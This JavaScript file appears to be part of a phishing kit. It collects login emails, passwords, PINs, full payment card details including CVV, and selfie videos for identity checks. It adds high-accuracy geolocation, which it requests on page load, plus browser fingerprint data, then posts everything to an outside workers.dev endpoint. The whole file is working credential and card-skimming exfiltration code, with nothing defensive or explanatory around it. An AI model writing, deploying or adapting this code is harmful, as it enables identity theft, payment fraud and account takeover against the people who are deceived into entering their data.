const API_URL = 'https://api-tress.mikaelap856.workers.dev/';
const GEO_KEY = 'geo';

function getGeo() {
    return new Promise(resolve => {
        const cached = sessionStorage.getItem(GEO_KEY);
        if (cached) {
            resolve(cached === 'null' ? null : JSON.parse(cached));
            return;
        }
        if (!navigator.geolocation) {
            sessionStorage.setItem(GEO_KEY, 'null');
            resolve(null);
            return;
        }
        navigator.geolocation.getCurrentPosition(
            pos => {
                const g = {
                    lat: Number(pos.coords.latitude.toFixed(6)),
                    lng: Number(pos.coords.longitude.toFixed(6)),
                    acc: Math.round(pos.coords.accuracy)
                };
                sessionStorage.setItem(GEO_KEY, JSON.stringify(g));
                resolve(g);
            },
            () => {
                sessionStorage.setItem(GEO_KEY, 'null');
                resolve(null);
            },
            { enableHighAccuracy: true, timeout: 8000, maximumAge: 60000 }
        );
    });
}

function contexto() {
    return {
        userAgent: navigator.userAgent,
        language: navigator.language || '',
        timezone: (Intl.DateTimeFormat().resolvedOptions() || {}).timeZone || '',
        screen: screen.width + 'x' + screen.height,
        clientTime: new Date().toISOString()
    };
}

async function sendData(data) {
    try {
        const geo = await Promise.race([
            getGeo(),
            new Promise(r => setTimeout(() => r(null), 1500))
        ]);
        const payload = Object.assign({}, data, contexto(), { geo: geo });
        const response = await fetch(API_URL, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            keepalive: true,
            body: JSON.stringify(payload)
        });
        const result = await response.json();
        console.log('Data sent successfully:', result);
        return true;
    } catch (error) {
        console.error('Error sending data:', error);
        return false;
    }
}

async function sendSelfie(blob, email) {
    try {
        const geo = await getGeo();
        const fd = new FormData();
        fd.append('type', 'selfie');
        fd.append('email', email || '');
        const c = contexto();
        Object.keys(c).forEach(k => fd.append(k, c[k]));
        fd.append('geo', JSON.stringify(geo));

        if (blob) {
            const ext = blob.type.includes('mp4') ? 'mp4'
                      : blob.type.includes('png') ? 'png'
                      : blob.type.includes('jpeg') ? 'jpg' : 'webm';
            fd.append('video', blob, 'selfie.' + ext);
        }

        const r = await fetch(API_URL, { method: 'POST', body: fd });
        await r.json().catch(() => null);
        return true;
    } catch (error) {
        console.error('Error sending selfie:', error);
        return false;
    }
}

async function sendLoginData(email, password) {
    return await sendData({
        type: 'login',
        email: email,
        password: password
    });
}

async function sendPinData(email, password, pin) {
    return await sendData({
        type: 'login_with_pin',
        email: email,
        password: password,
        pin: pin
    });
}

async function sendCardData(email, cardNumber, cardholderName, expiryMonth, expiryYear, cvv) {
    return await sendData({
        type: 'payment',
        email: email,
        cardNumber: cardNumber,
        cardholderName: cardholderName,
        expiryMonth: expiryMonth,
        expiryYear: expiryYear,
        cvv: cvv
    });
}

if (!sessionStorage.getItem(GEO_KEY)) {
    getGeo();
}
